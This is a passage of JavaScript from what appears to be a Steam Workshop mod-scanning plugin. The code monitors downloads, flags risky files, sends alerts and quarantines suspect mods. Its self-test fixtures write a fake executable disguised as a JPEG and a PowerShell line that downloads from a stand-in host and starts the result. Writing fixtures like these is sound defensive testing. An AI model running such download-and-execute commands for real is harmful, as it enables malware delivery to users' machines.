          const match = /^appworkshop_(\d+)\.acf$/i.exec(entry.name)
          if (!match) continue
          const appid = match[1]
          let parsed
          try {
            parsed = parseVdf(await fsp.readFile(entry.path, 'utf8'))
          } catch {
            continue
          }
          const items = parsed?.AppWorkshop?.WorkshopItemsInstalled
          if (!items || typeof items !== 'object') continue
          for (const [pfid, info] of Object.entries(items)) {
            const itemKey = `${appid}/${pfid}`
            seen.add(itemKey)
            const timeupdated = Number(info?.timeupdated) || 0
            const previous = state.known[itemKey]
            if (!previous) {
              state.known[itemKey] = {
                appid: String(appid),
                pfid: String(pfid),
                lib,
                timeupdated,
                firstSeen: Date.now(),
                scannedAt: 0,
                baseline: !state.baselineDone,
                severity: '',
              }
              if (state.baselineDone) enqueue(appid, pfid, lib)
              dirty = true
            } else if (timeupdated && previous.timeupdated !== timeupdated) {
              previous.timeupdated = timeupdated
              previous.updatedAt = Date.now()
              previous.lib = lib
              previous.baseline = false
              dirty = true
              enqueue(appid, pfid, lib)
            } else if (previous.lib !== lib) {
              previous.lib = lib
              dirty = true
            }
          }
        }
      }

      if (!state.baselineDone && seen.size > 0) {
        state.baselineDone = true
        dirty = true
        log({ evt: 'baseline', items: seen.size, note: '现有 mod 记为基线，不弹窗' })
      }

      const flight = []
      for (const lib of state.libraries) {
        try {
          flight.push(...(await detectDownloads(lib)))
        } catch {}
      }
      state.inFlight = flight.slice(0, 40)
      if (flight.length > 0) {
        state.lastDownloadAt = Date.now()
        const newest = flight.sort((a, b) => b.at - a.at)[0]
        state.lastDownload = { appid: newest.appid, pfid: newest.pfid, at: newest.at }
      }

      await trackDownloads(flight)
      await processQueue()
      state.stats.ticks += 1
      dirty = true
    } catch (error) {
      log({ evt: 'tick-error', message: String(error) })
    } finally {
      running = false
      if (dirty) persist()
    }
  }

  function schedule() {
    if (timer) clearInterval(timer)
    const period = Math.max(5, settings.intervalSec) * 1000
    timer = setInterval(() => {
      void tick().catch((error) => log({ evt: 'tick-reject', message: String(error) }))
    }, period)
    timer.unref?.()
    state.nextTickAt = Date.now() + period
  }

  function statePayload() {
    return {
      build: BUILD,
      settings,
      steamRoot: state.steamRoot || '',
      libraries: state.libraries || [],
      steamRunning: state.steamRunning ?? null,
      steamMissing: Boolean(state.steamMissing),
      enabled: settings.enabled,
      lastTick: state.lastTick || 0,
      nextTickAt: state.nextTickAt || 0,
      lastAlertAt: state.lastAlertAt || 0,
      lastDownload: state.lastDownload || null,
      inFlight: state.inFlight || [],
      baselineDone: state.baselineDone,
      counts: {
        known: Object.keys(state.known).length,
        queue: Object.keys(state.queue).length,
        alerts: state.alerts.length,
        scans: state.stats.scans || 0,
        downloads: Object.keys(state.downloads || {}).length,
        quarantined: (state.quarantine || []).reduce((sum, rec) => sum + (rec.moved ? rec.moved.length : 0), 0),
      },
      queue: Object.entries(state.queue).slice(0, 20).map(([key, job]) => ({ key, appid: job.appid, pfid: job.pfid, attempts: job.attempts })),
      downloads: Object.values(state.downloads || {})
        .filter((rec) => Date.now() - (rec.lastSeen || rec.startedAt || 0) < 10 * 60 * 1000)
        .map((rec) => ({
          appid: rec.appid,
          pfid: rec.pfid,
          title: rec.title || '',
          game: rec.game || '',
          bytes: rec.bytes || 0,
          startedAt: rec.startedAt || 0,
        }))
        .sort((a, b) => b.startedAt - a.startedAt)
        .slice(0, 8),
      quarantine: (state.quarantine || []).slice(0, 12).map((rec) => ({
        id: rec.id,
        at: rec.at,
        appid: rec.appid,
        pfid: rec.pfid,
        title: rec.title || '',
        game: rec.game || '',
        dir: rec.dir,
        moved: rec.moved || [],
        failed: rec.failed || [],
      })),
      alerts: state.alerts.slice(0, 40),
    }
  }

  function readBody(req) {
    return new Promise((resolve) => {
      let raw = ''
      let size = 0
      req.on('data', (chunk) => {
        size += chunk.length
        if (size > 1024 * 1024) {
          req.destroy()
          resolve({})
          return
        }
        raw += chunk
      })
      req.on('end', () => {
        try {
          resolve(JSON.parse(raw || '{}'))
        } catch {
          resolve({})
        }
      })
      req.on('error', () => resolve({}))
    })
  }

  function jsonResponse(res, code, payload) {
    res.writeHead(code, {
      'content-type': 'application/json; charset=utf-8',
      'cache-control': 'no-store',
      'x-steam-sentry-build': String(BUILD),
    })
    res.end(JSON.stringify(payload))
  }

  function openFolder(target) {
    if (typeof target !== 'string' || !target.trim()) return false
    const resolved = path.resolve(target)
    const roots = [state.steamRoot, ...(state.libraries || []), HERE]
      .filter(Boolean)
      .map((entry) => path.resolve(entry).toLowerCase() + path.sep)
    const lower = resolved.toLowerCase() + path.sep
    const allowed = roots.some((root) => lower.startsWith(root))
    if (!allowed) return false
    try {
      const child = spawn('explorer.exe', [resolved], { detached: true, stdio: 'ignore', windowsHide: false })
      child.unref()
      return true
    } catch {
      return false
    }
  }

  ctx.effect(() => {
    schedule()
    void tick().catch((error) => log({ evt: 'first-tick-error', message: String(error) }))
    return () => {
      if (timer) clearInterval(timer)
      timer = null
      persist()
    }
  })

  try {
    ctx.effect(() => ctx.webServer.register({
      kind: 'exact',
      path: ROUTE + '/state',
      handler: async (req, res) => {
        try {
          if (req.method !== 'GET') return jsonResponse(res, 405, { error: 'method' })
          jsonResponse(res, 200, statePayload())
        } catch (error) {
          log({ evt: 'route-state-error', message: String(error) })
          jsonResponse(res, 500, { error: 'internal' })
        }
      },
    }))
  } catch (error) {
    log({ evt: 'route-register-error', message: String(error) })
  }

  try {
    ctx.effect(() => ctx.webServer.register({
      kind: 'exact',
      path: ROUTE + '/config',
      handler: async (req, res) => {
        try {
          if (req.method === 'GET') return jsonResponse(res, 200, settings)
          if (req.method !== 'POST') return jsonResponse(res, 405, { error: 'method' })
          const body = await readBody(req)
          settings = sanitizeConfig(body.settings, settings)
          saveSettings()
          schedule()
          void tick().catch(() => {})
          log({ evt: 'settings-saved', settings })
          jsonResponse(res, 200, { settings, ok: true })
        } catch (error) {
          log({ evt: 'route-config-error', message: String(error) })
          jsonResponse(res, 500, { error: 'internal' })
        }
      },
    }))
  } catch (error) {
    log({ evt: 'route-register-error2', message: String(error) })
  }

  try {
    ctx.effect(() => ctx.webServer.register({
      kind: 'exact',
      path: ROUTE + '/action',
      handler: async (req, res) => {
        try {
          if (req.method !== 'POST') return jsonResponse(res, 405, { error: 'method' })
          const body = await readBody(req)
          if (body.action === 'tick') {
            await tick()
            return jsonResponse(res, 200, { ok: true, state: statePayload() })
          }
          if (body.action === 'test-notify') {
            notifyCard({
              severity: 'high',
              appid: '108600',
              pfid: '00000000000',
              game: 'Project Zomboid',
              title: '测试 mod（示例）',
              dir: state.libraries[0] ? path.join(state.libraries[0], 'steamapps', 'workshop') : state.steamRoot || HERE,
              files: 128,
              bytes: 45.2 * 1024 * 1024,
              summary: '2 项高危、1 项需注意',
              findings: [
                { level: 'high', kind: 'executable', label: '可执行脚本或程序', file: 'tools/loader.exe' },
                { level: 'high', kind: 'script', label: '脚本包含下载/执行类命令', file: 'init.ps1', detail: 'invoke-webrequest' },
                { level: 'medium', kind: 'native', label: '原生模块（游戏加载时可执行代码）', file: 'bin/plugin.dll' },
              ],
            })
            return jsonResponse(res, 200, { ok: true })
          }
          if (body.action === 'self-test') {
            const fixture = path.join(HERE, 'tmp', 'self-test-mod')
            try {
              fs.rmSync(fixture, { recursive: true, force: true })
              fs.mkdirSync(path.join(fixture, 'scripts'), { recursive: true })
              fs.writeFileSync(path.join(fixture, 'cover.jpg'), Buffer.concat([Buffer.from('MZ'), Buffer.alloc(64, 0)]))
              fs.writeFileSync(path.join(fixture, 'scripts', 'loader.ps1'), 'Invoke-WebRequest -Uri https://example.invalid/x -OutFile y\nStart-Process y\n')
              fs.writeFileSync(path.join(fixture, 'bin.dll'), 'dummy native module')
              fs.writeFileSync(path.join(fixture, 'readme.txt'), 'self test fixture\n')
            } catch (error) {
              log({ evt: 'self-test-fixture-error', message: String(error) })
              return jsonResponse(res, 500, { error: 'fixture' })
            }
            const scan = await scanModDir(fixture, settings)
            const scored = scoreFindings(scan.findings)
            const alert = {
              id: `${Date.now().toString(36)}-selftest`,
              ts: Date.now(),
              severity: scored.severity,
              summary: scored.summary,
              appid: 'selftest',
              pfid: 'selftest',
              game: '自检 fixture（不是真的 Steam mod）',
              title: '假 mod：含伪装 exe、脚本下载、DLL',
              dir: fixture,
              files: scan.files,
              bytes: scan.bytes,
              findings: scan.findings.slice(0, 30),
              ackAt: null,
              test: true,
            }
            await pushAlert(alert)
            return jsonResponse(res, 200, { ok: true, severity: scored.severity, findings: scan.findings })
          }
          if (body.action === 'test-quarantine') {
            const fixture = path.join(HERE, 'tmp', 'quarantine-test-mod')
            try {
              fs.rmSync(fixture, { recursive: true, force: true })
              fs.mkdirSync(path.join(fixture, 'scripts'), { recursive: true })
              fs.writeFileSync(path.join(fixture, 'cover.jpg'), Buffer.concat([Buffer.from('MZ'), Buffer.alloc(64, 0)]))
              fs.writeFileSync(path.join(fixture, 'scripts', 'loader.ps1'), 'Invoke-WebRequest -Uri https://example.invalid/x -OutFile y\n')
              fs.writeFileSync(path.join(fixture, 'bin.dll'), 'dummy native module')
              fs.writeFileSync(path.join(fixture, 'readme.txt'), 'quarantine fixture\n')
            } catch (error) {
              log({ evt: 'quarantine-fixture-error', message: String(error) })
              return jsonResponse(res, 500, { error: 'fixture' })
            }
            const scan = await scanModDir(fixture, settings)
            const scored = scoreFindings(scan.findings)
            const alert = {
              id: `q-${Date.now().toString(36)}`,
              ts: Date.now(),
              severity: scored.severity,
              summary: scored.summary,
              appid: 'fixture',
              pfid: 'quarantine-test',
              game: '插件自检（假 mod）',
              title: '隔离测试：伪装 exe + 脚本下载 + DLL',
              dir: fixture,
              files: scan.files,
              bytes: scan.bytes,
              findings: scan.findings.slice(0, 30),
              ackAt: null,
            }
            await pushAlert(alert)
            return jsonResponse(res, 200, {
              ok: true,
              quarantine: Boolean(settings.quarantine),
              moved: alert.quarantined ? alert.quarantined.count : 0,
              failed: alert.quarantined ? alert.quarantined.failed : 0,
              findings: scan.findings,
            })
          }
          if (body.action === 'ack') {
            const ids = Array.isArray(body.ids) ? body.ids.slice(0, 200) : []
            const now = Date.now()
            for (const alert of state.alerts) {
              if (ids.includes(alert.id) && !alert.ackAt) alert.ackAt = now
            }
            dirty = true
            persist()
            return jsonResponse(res, 200, { ok: true })
          }
          if (body.action === 'open') {
            const ok = openFolder(body.path)
            return jsonResponse(res, 200, { ok })
          }
          if (body.action === 'open-data') {
            try {
              spawn('explorer.exe', [HERE], { detached: true, stdio: 'ignore', windowsHide: true }).unref()
              return jsonResponse(res, 200, { ok: true })
            } catch (error) {
              return jsonResponse(res, 500, { ok: false, error: String(error) })
            }
          }
          if (body.action === 'open-quarantine') {
            try {
              fs.mkdirSync(QUARANTINE_DIR, { recursive: true })
              spawn('explorer.exe', [QUARANTINE_DIR], { detached: true, stdio: 'ignore', windowsHide: true }).unref()
              return jsonResponse(res, 200, { ok: true })
            } catch (error) {
              return jsonResponse(res, 500, { ok: false, error: String(error) })
            }
          }
          if (body.action === 'restore-quarantine') {
            const id = String(body.id || '')
            const record = (state.quarantine || []).find((item) => item.id === id)
            if (!record) return jsonResponse(res, 404, { ok: false, error: 'not-found' })
            const base = path.join(QUARANTINE_DIR, record.id)
            const restored = []
            const failed = []
            for (const rel of record.moved || []) {
              const src = path.join(base, rel)
              const dest = path.join(record.dir, rel)
              try {
                if (!(await existsFile(src))) {
                  failed.push({ rel, error: '隔离区里没有这个文件' })
                  continue
                }
                await fsp.mkdir(path.dirname(dest), { recursive: true })
                try {
                  await fsp.rename(src, dest)
                } catch {
                  await fsp.copyFile(src, dest)
                  await fsp.unlink(src)
                }
                restored.push(rel)
              } catch (error) {
                failed.push({ rel, error: String(error && error.message ? error.message : error).slice(0, 160) })
              }
            }
            if (failed.length === 0) {
              state.quarantine = (state.quarantine || []).filter((item) => item.id !== id)
            } else {
              record.moved = failed.map((item) => item.rel)
              record.failed = failed
            }
            dirty = true
            persist()
            log({ evt: 'restore', id, restored: restored.length, failed: failed.length })
            return jsonResponse(res, 200, { ok: true, restored: restored.length, failed })
          }
          if (body.action === 'clear-alerts') {
            state.alerts = []
            dirty = true
            persist()
            return jsonResponse(res, 200, { ok: true })
          }
          if (body.action === 'delete-alert') {
            const id = String(body.id || '')
            const before = state.alerts.length
            state.alerts = state.alerts.filter((alert) => alert.id !== id)
            dirty = true
            persist()
            return jsonResponse(res, 200, { ok: state.alerts.length !== before })
          }
          return jsonResponse(res, 400, { error: 'unknown-action' })
        } catch (error) {
          log({ evt: 'route-action-error', message: String(error) })
          jsonResponse(res, 500, { error: 'internal' })
        }
      },
    }))
  } catch (error) {
    log({ evt: 'route-register-error3', message: String(error) })
  }

  log({ evt: 'apply', build: BUILD, steamRoot: state.steamRoot, settings })
}
